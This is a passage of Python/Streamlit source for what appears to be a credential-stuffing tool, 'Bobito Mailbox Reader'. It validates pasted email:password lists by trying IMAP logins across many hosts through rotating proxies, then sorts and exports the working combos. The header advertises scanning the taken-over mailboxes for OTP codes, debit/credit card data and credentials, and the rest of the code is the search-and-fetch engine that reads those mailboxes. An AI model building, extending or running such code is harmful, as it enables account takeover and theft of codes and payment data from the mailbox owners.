            real_imap_encoded = encode_imap_utf7(real_imap_folder)
            log_func(f"\n📂 [PROCESSING FOLDER] Label='{f_label}' -> IMAP Path='{real_imap_folder}' (Encoded: '{real_imap_encoded}')")
            folder_started = time.perf_counter()

            _attempts = 0
            while True:
                _attempts += 1
                try:
                    sel_typ, sel_data = mail.select(f'"{real_imap_encoded}"', readonly=True)
                    log_func(f"  ├─ [IMAP SELECT] Status: '{sel_typ}' | Response: {sel_data}")

                    if sel_typ != "OK":
                        log_func(f"  └─ ⚠️ Skipped folder '{f_label}': Failed to select IMAP path.")
                        break
                    try:
                        mailbox_size = int(sel_data[0])
                    except (TypeError, ValueError, IndexError):
                        mailbox_size = None

                    if mode == "FOLDER_ONLY" or not clean_query:
                        log_func("  ├─ [EXECUTING COMMAND] mail.search(None, 'ALL')")
                        typ, data = mail.search(None, "ALL")
                    else:
                        field_cmd = _normalize_search_fields(search_field)
                        terms = clean_query.split()

                        if len(terms) > 1:
                            max_terms = 60
                            log_func(f"  ├─ [MULTI-TERM SEARCH] Query has {len(terms)} keywords, using the first {min(len(terms), max_terms)}. Executing individual IMAP fetches...")
                            matched_ids_set = set()
                            for t_idx, term in enumerate(terms[:max_terms], 1):
                                log_func(f"  │   ├─ [Term #{t_idx}/{min(len(terms), max_terms)}]: '{term}'")
                                sub_typ, sub_data = execute_imap_search_safely(
                                    mail, field_cmd, term, log_func, folder_progress,
                                    mailbox_size, max_search_depth,
                                )
                                if sub_typ in ("OK", "OK_FALLBACK") and sub_data and sub_data[0]:
                                    found_ids = (sub_data[0] or b"").split()
                                    matched_ids_set.update(found_ids)
                                    log_func(f"  │   └─ Matches for '{term}': {len(found_ids)} IDs")
                            typ = "OK"
                            data = [b" ".join(sorted(matched_ids_set, key=lambda x: int(x)))]
                        else:
                            log_func(f"  ├─ [SINGLE-TERM SEARCH] Querying term: '{clean_query}' via fields {field_cmd}")
                            typ, data = execute_imap_search_safely(
                                mail, field_cmd, clean_query, log_func, folder_progress,
                                mailbox_size, max_search_depth,
                            )

                    log_func(f"  ├─ [IMAP SEARCH RESPONSE] Status: '{typ}' | "
                             f"Results: {_imap_search_summary(data)}")
                    ids = (data[0] or b"").split() if typ in ("OK", "OK_FALLBACK") and data else []

                    if sort_order == "Newest First":
                        ids = list(reversed(ids))

                    log_func(f"  ├─ [FOLDER MATCHES] '{f_label}' returned {len(ids)} IDs.")
                    log_func(f"  └─ [FOLDER TIMING] '{f_label}': "
                             f"{time.perf_counter() - folder_started:.2f}s")
                    if progress_callback:
                        progress_callback(
                            f"Finished {f_label}: {len(ids):,} match(es) "
                            f"({folder_index}/{len(target_folders)} folders)"
                        )
                    for mid in ids:
                        collected.append((f_label, mid))
                    break

                except MsVerdict as mv:
                    log_func(f"  └─ ❌ [MICROSOFT VERDICT] {mv.verdict}: {mv.detail}")
                    raise
                except _SOCKET_DEAD as ex:
                    if _attempts > 1:
                        log_func(f"  └─ ❌ [CONNECTION LOST] Folder '{f_label}' gave up after a reconnect: {ex}")
                        break
                    log_func(f"  ├─ ⚠️ [CONNECTION LOST] '{f_label}': {ex} - reconnecting once...")
                    try:
                        mail = _reconnect()
                        log_func("  ├─ 🔌 [RECONNECTED] Retrying the folder.")
                    except Exception as rex:
                        log_func(f"  └─ ❌ [RECONNECT FAILED] {rex}")
                        break
                except Exception as ex:
                    log_func(f"  └─ ❌ [EXCEPTION ERROR] Querying folder '{f_label}' failed: {ex}")
                    break

        if match_ids_out is not None:
            match_ids_out[:] = collected
        total_matched_all_folders = len(collected)

        total_pages_here = max(1, math.ceil(total_matched_all_folders / max(1, page_size)))
        page_number = max(1, min(int(page_number or 1), total_pages_here))
        start_idx = (page_number - 1) * page_size
        end_idx = start_idx + page_size
        target_slice = collected[start_idx:end_idx]

        log_func(f"  ├─ [PAGINATION RANGE] Global matches: {total_matched_all_folders} | Page {page_number}/{total_pages_here} | Slice ({start_idx}:{end_idx}) = {len(target_slice)} IDs")

        prefetched_search_headers = {}
        if mode == "SEARCH" and defer_search_bodies and target_slice:
            header_groups = []
            for row in target_slice:
                if not header_groups or header_groups[-1][0][0] != row[0]:
                    header_groups.append([])
                header_groups[-1].append(row)

            for group in header_groups:
                f_label = group[0][0]
                real_imap_encoded = encode_imap_utf7(get_imap_path(f_label))
                try:
                    sel_typ, sel_data = mail.select(f'"{real_imap_encoded}"', readonly=True)
                    if sel_typ != "OK":
                        log_func(f"  ├─ [SEARCH HEADER PREFETCH] Could not select "
                                 f"'{f_label}': {sel_typ} {sel_data}; using individual fetches.")
                        continue
                    for offset in range(0, len(group), 50):
                        batch = group[offset:offset + 50]
                        mids = [mid for _, mid in batch]
                        id_set = set(mids)
                        batch_started = time.perf_counter()
                        try:
                            typ, fetch_data = mail.fetch(
                                ",".join(mid.decode("ascii") for mid in mids),
                                "(FLAGS BODY.PEEK[HEADER])",
                            )
                        except Exception as ex:
                            log_func(f"  ├─ [SEARCH HEADER PREFETCH] Batch for "
                                     f"'{f_label}' failed: {ex}; using individual fetches.")
                            continue
                        if typ == "OK":
                            batch_map = _imap_batch_fetch_map(fetch_data)
                            for mid in mids:
                                item = batch_map.get(mid)
                                if item is not None and mid in id_set:
                                    prefetched_search_headers[(f_label, mid)] = item
                        else:
                            log_func(f"  ├─ [SEARCH HEADER PREFETCH] Batch for "
                                     f"'{f_label}' returned {typ}; using individual fetches.")
                        log_func(f"  ├─ [SEARCH HEADER PREFETCH] '{f_label}': "
                                 f"{len(mids)} header(s) fetched in "
                                 f"{time.perf_counter() - batch_started:.2f}s.")
                except _SOCKET_DEAD as ex:
                    log_func(f"  ├─ [SEARCH HEADER PREFETCH] Connection lost in "
                             f"'{f_label}': {ex}; reconnecting before message fetch.")
                    try:
                        mail = _reconnect()
                    except Exception as rex:
                        log_func(f"  ├─ [SEARCH HEADER PREFETCH] Reconnect failed: {rex}; "
                                 "remaining messages will use individual fetches.")
                except Exception as ex:
                    log_func(f"  ├─ [SEARCH HEADER PREFETCH] Failed in '{f_label}': {ex}; "
                             "using individual fetches.")

        last_sel = None
        for idx, (f_label, mid) in enumerate(target_slice, 1):
            _attempts = 0
            while True:
                _attempts += 1
                try:
                    real_imap_folder = get_imap_path(f_label)
                    real_imap_encoded = encode_imap_utf7(real_imap_folder)

                    if last_sel != real_imap_encoded:
                        sel_typ, sel_data = mail.select(f'"{real_imap_encoded}"', readonly=True)
                        if sel_typ != "OK":
                            log_func(f"  │   ├─ [Msg ID #{mid.decode()}] ⚠️ SELECT '{f_label}' failed "
                                     f"({sel_typ} {sel_data}) - skipped.")
                            last_sel = None
                            break
                        last_sel = real_imap_encoded

                    msg_start = time.time()
                    prefetched_item = prefetched_search_headers.get((f_label, mid))
                    body_loaded = not (mode == "SEARCH" and defer_search_bodies)
                    if body_loaded:
                        typ, msgdata = mail.fetch(mid, "(FLAGS BODY.PEEK[])")
                    elif prefetched_item is not None:
                        typ = "OK"
                        msgdata = [prefetched_item]
                    else:
                        typ, msgdata = mail.fetch(mid, "(FLAGS BODY.PEEK[HEADER])")

                    if typ != "OK" or not msgdata or not isinstance(msgdata[0], tuple):
                        if not body_loaded:
                            log_func(f"  │   ├─ [Msg ID #{mid.decode()}] ⚠️ Header-only FETCH failed; "
                                     "retrying with full message.")
                            typ, msgdata = mail.fetch(mid, "(FLAGS BODY.PEEK[])")
                            body_loaded = True
                        if typ != "OK" or not msgdata or not isinstance(msgdata[0], tuple):
                            log_func(f"  │   ├─ [Msg ID #{mid.decode()}] ⚠️ FETCH returned empty structure.")
                            break

                    raw_msg_bytes = msgdata[0][1]
                    flags_str = str(msgdata[0][0])
                    parsed_message = _parse_imap_message(
                        raw_msg_bytes, mid, f_label, flags_str,
                        load_body=body_loaded,
                    )
                    messages.append(parsed_message)

                    fetch_elapsed = round((time.time() - msg_start) * 1000, 2)
                    log_func(
                        f"  │   ├─ [Msg #{idx} | ID: {mid.decode()}] Parsed in {fetch_elapsed}ms | Size: {len(raw_msg_bytes)}B | "
                        f"From: '{parsed_message['from']}' | To: '{parsed_message['to']}' | "
                        f"Subject: '{parsed_message['subject']}' | Flags: {flags_str} | "
                        f"Body loaded={body_loaded} | Categories={parsed_message['categories']}"
                    )
                    break

                except MsVerdict as mv:
                    log_func(f"  │   └─ ❌ [MICROSOFT VERDICT] {mv.verdict}: {mv.detail}")
                    raise
                except _SOCKET_DEAD as ex:
                    if _attempts > 1:
                        log_func(f"  │   └─ ❌ [CONNECTION LOST] Message {mid!r} in '{f_label}' gave up after a reconnect: {ex}")
                        break
                    log_func(f"  │   ├─ ⚠️ [CONNECTION LOST] {mid!r} in '{f_label}': {ex} - reconnecting once...")
                    try:
                        mail = _reconnect()
                        last_sel = None
                        log_func("  │   ├─ 🔌 [RECONNECTED] Retrying the message.")
                    except Exception as rex:
                        log_func(f"  │   └─ ❌ [RECONNECT FAILED] {rex}")
                        break
                except Exception as ex:
                    log_func(f"  │   └─ ❌ [EXCEPTION ERROR] Message {mid!r} in '{f_label}' failed: {ex}")
                    break

        total_elapsed = round(time.time() - start_time, 2)

        page_rows = len(messages)
        if log_target == "SEARCH":
            st.session_state.search_total_matched_count = total_matched_all_folders
            st.session_state.search_page_rows = page_rows
        elif log_target == "OTP":
            st.session_state.otp_total_matched_count = total_matched_all_folders
            st.session_state.otp_page_rows = page_rows
        else:
            st.session_state.total_matched_count = total_matched_all_folders
            st.session_state.stream_page_rows = page_rows

        log_func(f"\n🏁 [ENGINE COMPLETE] Page messages: {page_rows} | Global matches: "
                 f"{total_matched_all_folders} | Execution time: {total_elapsed}s")
        return messages
    finally:
        _cache_resume()
# @@END 026 SEARCH_AND_FETCH


# @@BLOCK 027 HERO_AND_VALID deps=001,026
# Header (theme-synced from app.py's Theme Studio)
hero(
    "🚀📥 Bobito Mailbox Reader & Portal Hub Advanced IMAP Client",
    "Interactive Bot Intelligence, Dedicated OTP/Debit Card & Credentials Scanner, "
    "Multi-Field Search, Telegram/Blacklist Filter, Deep Diagnostic Instrumentation.",
    tags=["OTP Scanner", "Card / Debit", "Telegram Filter", "Bot Purge", "Deep Search", "Microsoft XOAUTH2"],
)

st.caption(
    f"Advanced IMAP Client with Interactive Bot Intelligence, Dedicated OTP, Debit/Credit Card & "
    f"Credentials Scanner, Multi-Field Search, Telegram/Blacklist Filter, and Deep Diagnostic Instrumentation. "
    f"— Theme in use: **{THEME.get('preset', DEFAULT_PRESET)}** (synced from the checker)"
)

# v13.48: Display Fit sits UNDER the header. It used to be called from block 001,
# which put both of its expanders above the hero and pushed the page title down -
# the exact thing fit() and fit_panel() were split apart to avoid. Call it once,
# here, and only here: a second call raises inside its own try/except.
auth.fit_panel(st)

valid = load_valid()
# @@END 027 HERO_AND_VALID


# @@BLOCK 028 DELETION_MANAGER deps=027
# --- Account Deletion Manager ---
with st.expander("🗑️ Account Deletion Manager", expanded=False):
    st.markdown("#### Permanent Account Deletion Options")
    clean_valid_accounts_list = valid_combos(valid)

    if clean_valid_accounts_list:
        # The mode selectbox is validated before it is built. Its options are
        # static, so a bad key can only arrive from a stale session, but the
        # check costs one comparison and removes the class of error entirely.
        _DEL_MODES = ["-- Choose Action --", "Delete Selected Valid Account(s)", "Delete ALL Valid Accounts"]
        if st.session_state.get("del_action_mode_sel") not in _DEL_MODES:
            st.session_state["del_action_mode_sel"] = _DEL_MODES[0]

        del_action_mode = st.selectbox(
            "Select Deletion Mode",
            _DEL_MODES,
            key="del_action_mode_sel"
        )

        if del_action_mode == "Delete Selected Valid Account(s)":
            if "select_all_accounts_chk" not in st.session_state:
                st.session_state["select_all_accounts_chk"] = False

            # v13.56: THE MULTISELECT USED TO OUTLIVE ITS OWN OPTIONS.
            # `accounts_to_del_multiselect` keeps its values across a rerun while
            # clean_valid_accounts_list shrinks by whatever was just deleted, and
            # st.multiselect raises "Every Multiselect default value must exist in
            # options" when a stored value is no longer offered. Pruning here is
            # legal because neither widget below exists yet this run.
            _del_stored = st.session_state.get("accounts_to_del_multiselect")
            if not isinstance(_del_stored, list):
                st.session_state["accounts_to_del_multiselect"] = []
            else:
                _del_kept = [a for a in _del_stored if a in clean_valid_accounts_list]
                if _del_kept != _del_stored:
                    st.session_state["accounts_to_del_multiselect"] = _del_kept
                    # the selection is now partial, so Select All would be lying
                    st.session_state["select_all_accounts_chk"] = False

            def toggle_select_all():
                if st.session_state.select_all_accounts_chk:
                    st.session_state.accounts_to_del_multiselect = list(clean_valid_accounts_list)
                else:
                    st.session_state.accounts_to_del_multiselect = []

            col_sel1, col_sel2 = st.columns([3, 1])
            with col_sel2:
                st.markdown("<br>", unsafe_allow_html=True)
                st.checkbox("Select All", key="select_all_accounts_chk", on_change=toggle_select_all)

            with col_sel1:
                selected_accounts_to_delete = st.multiselect(
                    "Select Account(s) to Permanently Delete",
                    clean_valid_accounts_list,
                    key="accounts_to_del_multiselect"
                )

            if selected_accounts_to_delete:
                if st.button("🗑️ Permanently Delete Selected Account(s)", type="primary", width="stretch"):
                    # v13.86: the toast used to claim every selected row was
                    # deleted whether or not any file was rewritable. Count the
                    # files and say so, including when the count is zero.
                    _files_hit = 0
                    for acc in selected_accounts_to_delete:
                        try:
                            _files_hit += delete_specific_account_from_storage(acc) or 0
                        except Exception:
                            pass
                    if _files_hit:
                        flash(f"Permanently deleted {len(selected_accounts_to_delete)} account(s) "
                              f"from {_files_hit} file(s).")
                    else:
                        flash(f"{len(selected_accounts_to_delete)} account(s) were selected but no "
                              f"file could be rewritten.", "warning")
                    save_session_cache()
                    st.rerun()

        elif del_action_mode == "Delete ALL Valid Accounts":
            st.warning("⚠️ Warning: This will permanently remove all stored valid accounts from local record files!")
            confirm_all = st.checkbox("I confirm I want to delete ALL valid accounts permanently", key="confirm_del_all_checkbox")
            if confirm_all:
                if st.button("🚨 Permanently Delete ALL Accounts", type="primary", width="stretch"):
                    try:
                        _files_hit = clear_all_valid_accounts_storage() or 0
                    except Exception:
                        _files_hit = 0
                    if _files_hit:
                        flash(f"Permanently deleted all valid accounts from {_files_hit} file(s).")
                    else:
                        flash("Nothing to clear - no valid-account file could be rewritten.", "warning")
                    save_session_cache()
                    st.rerun()
    else:
        st.caption("No valid accounts currently available for deletion.")
# @@END 028 DELETION_MANAGER


# @@BLOCK 029 ACCOUNT_PICKER deps=028
# --- Keyboard Search & Filter Box ---
account_filter_query = st.text_input("🔍 Filter Valid Accounts (Type to search with keyboard)", placeholder="Type email, domain, or timestamp...").strip().lower()

if account_filter_query:
    filtered_options = []
    i = 0
    while i < len(valid):
        item = valid[i]
        if item.startswith("# Found:"):
            if i + 1 < len(valid) and account_filter_query in valid[i+1].lower():
                filtered_options.append(item)
                filtered_options.append(valid[i+1])
            i += 2
        else:
            if account_filter_query in item.lower():
                filtered_options.append(item)
            i += 1
    valid_dropdown_options = filtered_options if filtered_options else ["none"]
else:
    valid_dropdown_options = valid if valid else ["none"]

# Preselect: forced_account wins, else last used. The widget itself owns the
# key afterwards, so we seed/repair the key BEFORE the widget is created.
default_index = 0
if st.session_state.get("forced_account") in valid_dropdown_options:
    default_index = valid_dropdown_options.index(st.session_state["forced_account"])
else:
    last_acc = load_last_account()
    if last_acc in valid_dropdown_options:
        default_index = valid_dropdown_options.index(last_acc)

_pending_sel = st.session_state.pop("_pending_selected_account", None)
if _pending_sel and _pending_sel in valid_dropdown_options:
    st.session_state["selected_account"] = _pending_sel

if st.session_state.get("selected_account") not in valid_dropdown_options:
    st.session_state["selected_account"] = (
        valid_dropdown_options[default_index] if valid_dropdown_options else "none"
    )

pick = st.selectbox("Valid account", valid_dropdown_options, key="selected_account")

actual_pick = "none"
if pick and pick != "none":
    if pick.startswith("# Found:"):
        st.warning("Please select the email:password combo below the timestamp (timestamps are non-clickable labels).")
        actual_pick = "none"
    else:
        actual_pick = pick.strip()

if actual_pick and actual_pick != "none" and ":" in actual_pick:
    # v13.86: this wrote last_account.txt AND the whole session cache on every
    # single rerun, including runs where the selection had not moved - a disk
    # write per keystroke in the filter box. Only a CHANGE writes now.
    if st.session_state.get("_last_acc_written") != actual_pick:
        st.session_state["_last_acc_written"] = actual_pick
        save_last_account(actual_pick)
        save_session_cache()
# @@END 029 ACCOUNT_PICKER


# @@BLOCK 030 SIDEBAR_HUB deps=029
st.sidebar.header("Account & Connection Hub")

st.sidebar.checkbox(
    "🌐 Route mailbox connections through proxy",
    key="reader_use_proxy",
    help="Off (default) connects directly. On routes IMAP through the first proxy from proxies.txt. "
         "v13.37: the node is PROBED against the target host first and rotated on failure."
)

clean_download_lines = valid_combos(valid)
if clean_download_lines:
    valid_text_data = "\n".join(clean_download_lines)
    st.sidebar.download_button(
        label="📥 Download Valid Mail List",
        data=valid_text_data,
        file_name=f"valid_accounts_{len(clean_download_lines)}.txt",
        mime="text/plain",
        width="stretch",
        key="dl_valid_list"
    )

    # v13.86: the bundle was rebuilt on EVERY rerun - walking and re-zipping
    # every result file whenever an mtime moved, including mid-fetch from a
    # sidebar that may not even be open. The writer is paused while a fetch loop
    # owns the disk, so the last blob is served instead of competing with it.
    if _CACHE_PAUSE["n"] == 0 or _ZIP_CACHE.get("blob") is None:
        zip_bytes = generate_all_mail_zip()
    else:
        zip_bytes = _ZIP_CACHE.get("blob") or b""
    st.sidebar.download_button(
        label="📦 Download All Mail Lists (ZIP)",
        data=zip_bytes,
        file_name="all_mail_results_bundle.zip",
        mime="application/zip",
        width="stretch",
        key="dl_all_zip"
    )
# @@END 030 SIDEBAR_HUB


# @@BLOCK 031 SIDEBAR_CONFIG deps=029
# App Configuration Settings Drawer
with st.sidebar.expander("⚙️ App Configuration Settings", expanded=False):
    cfg = st.session_state.app_config

    # Every field is seeded and created key-only. They had NO key, so an edit
    # vanished on the next rerun before the Save button could see it, and value=
    # plus a key would warn once the key is seeded.
    # Both numbers are clamped into the widget range at seed time: a hand-edited
    # app_config.json holding 999 or port 0 would otherwise raise inside
    # st.number_input before the panel could render.
    if "cfg_timeout" not in st.session_state:
        try:
            _t = int(cfg.get("connection_timeout", 15))
        except (TypeError, ValueError):
            _t = 15
        st.session_state["cfg_timeout"] = max(5, min(300, _t))
    if "cfg_port" not in st.session_state:
        try:
            _p = int(cfg.get("imap_port", 993))
        except (TypeError, ValueError):
            _p = 993
        st.session_state["cfg_port"] = max(1, min(65535, _p))
    if "cfg_fallback" not in st.session_state:
        st.session_state["cfg_fallback"] = bool(cfg.get("auto_fallback_probing", True))
    if "cfg_starttls" not in st.session_state:
        st.session_state["cfg_starttls"] = bool(cfg.get("try_starttls", True))
    if "cfg_altuser" not in st.session_state:
        st.session_state["cfg_altuser"] = bool(cfg.get("try_alt_username", True))
    if "cfg_selfsigned" not in st.session_state:
        st.session_state["cfg_selfsigned"] = bool(cfg.get("allow_self_signed", True))

    new_timeout = st.number_input("Connection Timeout (seconds)", min_value=5, max_value=300, key="cfg_timeout")
    new_port = st.number_input("Default IMAP Port", min_value=1, max_value=65535, key="cfg_port")
    new_fallback = st.checkbox("Enable Auto-Fallback Host Probing (Spectrum/Charter/TWC)", key="cfg_fallback")
    new_starttls = st.checkbox(
        "Try STARTTLS upgrade on port 143 (plaintext 143 still tried either way)",
        key="cfg_starttls",
        help="Ticked: the ladder is implicit-TLS on the configured port, then STARTTLS on 143, "
             "then cleartext 143. Unticked: the STARTTLS rung is skipped entirely, but the "
             "cleartext 143 rung still runs so legacy servers stay reachable."
    )
    new_altuser = st.checkbox("Try local-part username on auth failure", key="cfg_altuser")
    new_selfsigned = st.checkbox(
        "Allow self-signed / expired certificates",
        key="cfg_selfsigned",
        help="Untick to require a valid, hostname-matching certificate. This setting was in the "
             "config file but the page hardcoded verify=False in both the implicit and STARTTLS rung, "
             "so it could never take effect."
    )

    if st.button("💾 Save App Settings", type="secondary", width="stretch"):
        st.session_state.app_config["connection_timeout"] = new_timeout
        st.session_state.app_config["imap_port"] = new_port
        st.session_state.app_config["auto_fallback_probing"] = new_fallback
        st.session_state.app_config["try_starttls"] = new_starttls
        st.session_state.app_config["try_alt_username"] = new_altuser
        st.session_state.app_config["allow_self_signed"] = new_selfsigned
        save_app_config(st.session_state.app_config)
        flash("App configuration updated and saved.")
        st.rerun()
# @@END 031 SIDEBAR_CONFIG


# @@BLOCK 032 SIDEBAR_BATCH deps=031
def append_result(kind: str, line: str) -> None:
    """Append one outcome to its results file. v13.40: only VALID was ever
    persisted; WRONG / APPASS / FAILED vanished on refresh."""
    # v13.43: the results dir was shared, so every user's wrong/appass/failed
    # rows leaked into the other users' valid list and into their ZIP.
    path = user_file(f"mail_results/{kind}.txt")
    key = _combo_of(line).lower()
    try:
        os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
        rows = []
        if os.path.exists(path):
            with open(path, encoding="utf-8", errors="ignore") as f:
                for old in f:
                    old = old.rstrip("\n")
                    if not old.strip():
                        continue
                    if _combo_of(old).lower() == key:
                        continue
                    rows.append(old)
        rows.append(line)
        # v13.86: unique temp name - two tabs of one user wrote the same .tmp.
        tmp = _tmp_path(path)
        try:
            with open(tmp, "w", encoding="utf-8") as f:
                f.write("\n".join(rows) + "\n")
            os.replace(tmp, path)
        finally:
            if os.path.exists(tmp):
                try:
                    os.remove(tmp)
                except Exception:
                    pass
    except Exception:
        pass


# Batch Account Importer & Validator Bar
st.sidebar.markdown("---")
st.sidebar.subheader("📋 Batch Account Importer & Validator")
batch_paste_input = st.sidebar.text_area(
    "Paste Multiple Accounts (email:pass)",
    key="batch_paste_text",
    placeholder="user1@charter.net:pass1\nuser2@spectrum.net:pass2",
    height=110
)
batch_host_override_input = st.sidebar.text_area(
    "Batch IMAP Host Overrides (comma, semicolon or newline separated)",
    key="batch_host_ov",
    placeholder="mobile.charter.net\nimap.spectrum.net",
    height=80
)

if st.sidebar.button("🚀 Validate & Import Batch Accounts", type="primary", width="stretch"):
    raw_lines = [l.strip() for l in batch_paste_input.splitlines() if l.strip() and not l.strip().startswith("#")]
    # v13.40: duplicates were re-validated and re-tabled.
    _seen, lines = set(), []
    for _l in raw_lines:
        _k = _combo_of(_l).lower()
        if _k and _k not in _seen:
            _seen.add(_k)
            lines.append(_l)

    if not lines:
        st.sidebar.error("Please paste at least one account in email:password format.")
    else:
        batch_logs = []
        table_rows = []
        valid_count = 0
        wrong_count = 0
        appass_count = 0
        login_drop_count = 0                       # v13.39
        failed_count = 0

        progress_bar = st.sidebar.progress(0)
        status_display = st.sidebar.empty()

        start_run_time = datetime.now()
        start_time_str = start_run_time.strftime("%Y-%m-%d %H:%M:%S")
        timestamp_str = f"# Started:{start_time_str}"
        new_valid_entries = [timestamp_str]

        cfg_timeout = st.session_state.app_config.get("connection_timeout", 15)
        cfg_port = st.session_state.app_config.get("imap_port", 993)
        cfg_alt_user = st.session_state.app_config.get("try_alt_username", True)

        user_host_overrides = [h.strip() for h in re.split(r'[,;\n]+', batch_host_override_input) if h.strip()]
        active_proxy_pool = [
            {
                "proxy": (p or {}).get("proxy"),
                "country": (p or {}).get("country", "?"),
                "region": (p or {}).get("region", "?"),
            }
            for p in (load_app_proxies() or [{"proxy": None, "country": "Direct", "region": "-"}])
        ]

        for idx, line in enumerate(lines):
          try:
            clean_line = _combo_of(line)
            row_time = datetime.now().strftime("%H:%M:%S")
            proxy_item = active_proxy_pool[idx % len(active_proxy_pool)]

            if ":" not in clean_line:
                failed_count += 1
                batch_logs.append(f"❌ [{row_time}] [SKIPPED] Invalid format: {line}")
                table_rows.append({
                    "Time": row_time,
                    "Status": "FAILED",
                    "Email:Password": line,
                    "Under-The-Hood Background Trace": f"Proxy: {proxy_item['proxy']} | Country: {proxy_item['country']} | Region: {proxy_item['region']} | Result: Invalid format (missing colon delimiter)"
                })
                continue

            email_val, pass_val = clean_line.split(":", 1)
            email_val = email_val.strip()
            pass_val = pass_val.strip()

            # v13.40: 'foo:bar' was dialled against imap.gmail.com.
            if "@" not in email_val or "." not in email_val.split("@")[-1] or not pass_val:
                failed_count += 1
                batch_logs.append(f"❌ [{row_time}] [SKIPPED] Not a usable email:pass — {clean_line}")
                table_rows.append({
                    "Time": row_time,
                    "Status": "FAILED",
                    "Email:Password": clean_line,
                    "Under-The-Hood Background Trace": "Rejected before dialling: missing '@', a dotted domain, or an empty password"
                })
                continue

            status_display.text(f"Testing ({idx+1}/{len(lines)}): {email_val} via {proxy_item['proxy']}")
            progress_bar.progress((idx + 1) / len(lines))

            domain_lower = email_val.split("@")[-1].lower() if "@" in email_val else ""

            cfg_fallback = st.session_state.app_config.get("auto_fallback_probing", True)
            if user_host_overrides:
                hosts_to_test = list(user_host_overrides)
                for h in candidate_hosts(email_val):
                    if h not in hosts_to_test:
                        hosts_to_test.append(h)
            elif cfg_fallback:
                hosts_to_test = candidate_hosts(email_val)
            else:
                # v13.40: auto_fallback_probing was saved and never read.
                _d = email_val.split("@")[-1].lower() if "@" in email_val else ""
                hosts_to_test = [f"imap.{_d}"] if _d else []

            # Zero-access guard: never let the loop be a no-op
            if not hosts_to_test:
                hosts_to_test = [f"imap.{domain_lower}", f"mail.{domain_lower}", domain_lower]

            # v13.40: proton/tuta were dialled on ~20 dead hosts first.
            if domain_lower in ZERO_ACCESS_PROVIDERS:
                hosts_to_test = hosts_to_test[:1]

            is_success = False
            status_type = "FAILED"
            connected_h = ""
            err_msg = ""
            auth_err = ""
            ms_verdict = None                              # v13.37
            trace_steps = []

            # v13.86: _last_socket_path is a process value. A row that never
            # opened a socket used to inherit the PREVIOUS row's path, so its
            # trace described a route this account never took.
            st.session_state["_last_socket_path"] = "not attempted"

            users_to_try = username_candidates(email_val) if cfg_alt_user else [email_val]

            # v13.40: cap the ladder. 20 hosts x 2 users x 15 s looked hung.
            max_hosts = 6 if not user_host_overrides else 12
            for h in hosts_to_test[:max_hosts]:
                test_m = None
                try:
                    trace_steps.append(f"Attempting IMAP TLS -> Host: {h}:{cfg_port} (STARTTLS/plain fallback enabled)")
                    _retries = max(0, int(st.session_state.app_config.get("max_batch_retries", 1)))
                    for _attempt in range(_retries + 1):
                        try:
                            test_m = connect_and_login(h, cfg_port, cfg_timeout,
                                                       proxy_item.get("proxy"),
                                                       users_to_try, pass_val, email_val)
                            break
                        except MsVerdict:
                            raise
                        except Exception as _re:
                            if _attempt >= _retries or not _looks_like_network_error(str(_re)):
                                raise
                            trace_steps.append(f"Retry {_attempt + 1}/{_retries} on {h}: {_re}")
                    trace_steps.append(f"Authenticated as '{email_val}'")
                    test_m.logout()
                    connected_h = h
                    is_success = True
                    status_type = "VALID"
                    trace_steps.append(f"Successfully authenticated against {h}:{cfg_port}")
                    break
                except MsVerdict as mv:                    # v13.37: definitive
                    ms_verdict = mv
                    err_msg = mv.detail
                    trace_steps.append(f"Microsoft verdict {mv.verdict}: {mv.detail}")
                    if test_m:
                        try:
                            test_m.logout()
                        except Exception:
                            pass
                    break
                except Exception as ex:
                    err_msg = str(ex)
                    if not auth_err and _looks_like_auth_error(err_msg):
                        auth_err = err_msg
                    trace_steps.append(f"Failed {h}: {err_msg}")
                    if test_m:
                        try:
                            test_m.logout()
                        except Exception:
                            pass

            if not is_success and ms_verdict is None and not err_msg:
                err_msg = "no host answered"

            _path = st.session_state.get("_last_socket_path", "direct")
            full_trace = f"Proxy: {proxy_item['proxy']} | Path: {_path} | Country: {proxy_item['country']} | Region: {proxy_item['region']} | Host: {connected_h or (hosts_to_test[0] if hosts_to_test else '-')} | Port: {cfg_port} | Steps Executed: " + " | ".join(trace_steps)

            if is_success:
                valid_count += 1
                found_timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                combo_str = f"{email_val}:{pass_val}"
                new_valid_entries.append(f"{combo_str} | Found: {found_timestamp}")
                batch_logs.append(f"✅ [{row_time}] [VALID] {email_val} via {connected_h} [Proxy: {proxy_item['proxy']} ({proxy_item['country']}, {proxy_item['region']})]")
            elif ms_verdict is not None:
                if ms_verdict.verdict == "WRONG":
                    wrong_count += 1
                    status_type = "WRONG"
                    append_result("wrong_passwords", f"{email_val}:{pass_val} | {ms_verdict.detail}")
                else:
                    appass_count += 1
                    status_type = "APPASS"
                    append_result("app_password_2fa", f"{email_val}:{pass_val} | {ms_verdict.detail}")
                batch_logs.append(f"{'❌' if status_type == 'WRONG' else '🔑'} [{row_time}] [{status_type}] {email_val} — {ms_verdict.detail}")
            else:
                # App-password wins over auth, network errors never count as WRONG
                classify_src = auth_err or err_msg
                if domain_lower in ZERO_ACCESS_PROVIDERS:
                    appass_count += 1
                    status_type = "APPASS"
                    append_result("app_password_2fa", f"{email_val}:{pass_val} | no standard IMAP endpoint")
                    batch_logs.append(f"🔑 [{row_time}] [APPASS] {email_val} — provider has no standard IMAP (needs app password / bridge)")
                elif _looks_like_app_password_error(classify_src):
                    appass_count += 1
                    status_type = "APPASS"
                    append_result("app_password_2fa", f"{email_val}:{pass_val} | {classify_src}")
                    batch_logs.append(f"🔑 [{row_time}] [APPASS] {email_val} — {classify_src}")
                elif _looks_like_auth_error(classify_src) and not _looks_like_network_error(classify_src):
                    wrong_count += 1
                    status_type = "WRONG"
                    append_result("wrong_passwords", f"{email_val}:{pass_val} | {classify_src}")
                    batch_logs.append(f"❌ [{row_time}] [WRONG] {email_val} — {classify_src}")
                elif _looks_like_login_drop(classify_src):
                    login_drop_count += 1
                    status_type = "LOGIN_DROPPED"
                    append_result("login_dropped_retry", f"{email_val}:{pass_val} | {classify_src}")
                    batch_logs.append(
                        f"🚪 [{row_time}] [LOGIN_DROPPED] {email_val} — server answered then closed "
                        f"the socket (* BYE); the password is still UNTESTED — {classify_src}")
                else:
                    failed_count += 1
                    status_type = "FAILED"
                    append_result("connection_failed", f"{email_val}:{pass_val} | {err_msg}")
                    batch_logs.append(f"⚠️ [{row_time}] [FAILED] {email_val} — {err_msg}")

            table_rows.append({
                "Time": row_time,
                "Status": status_type,
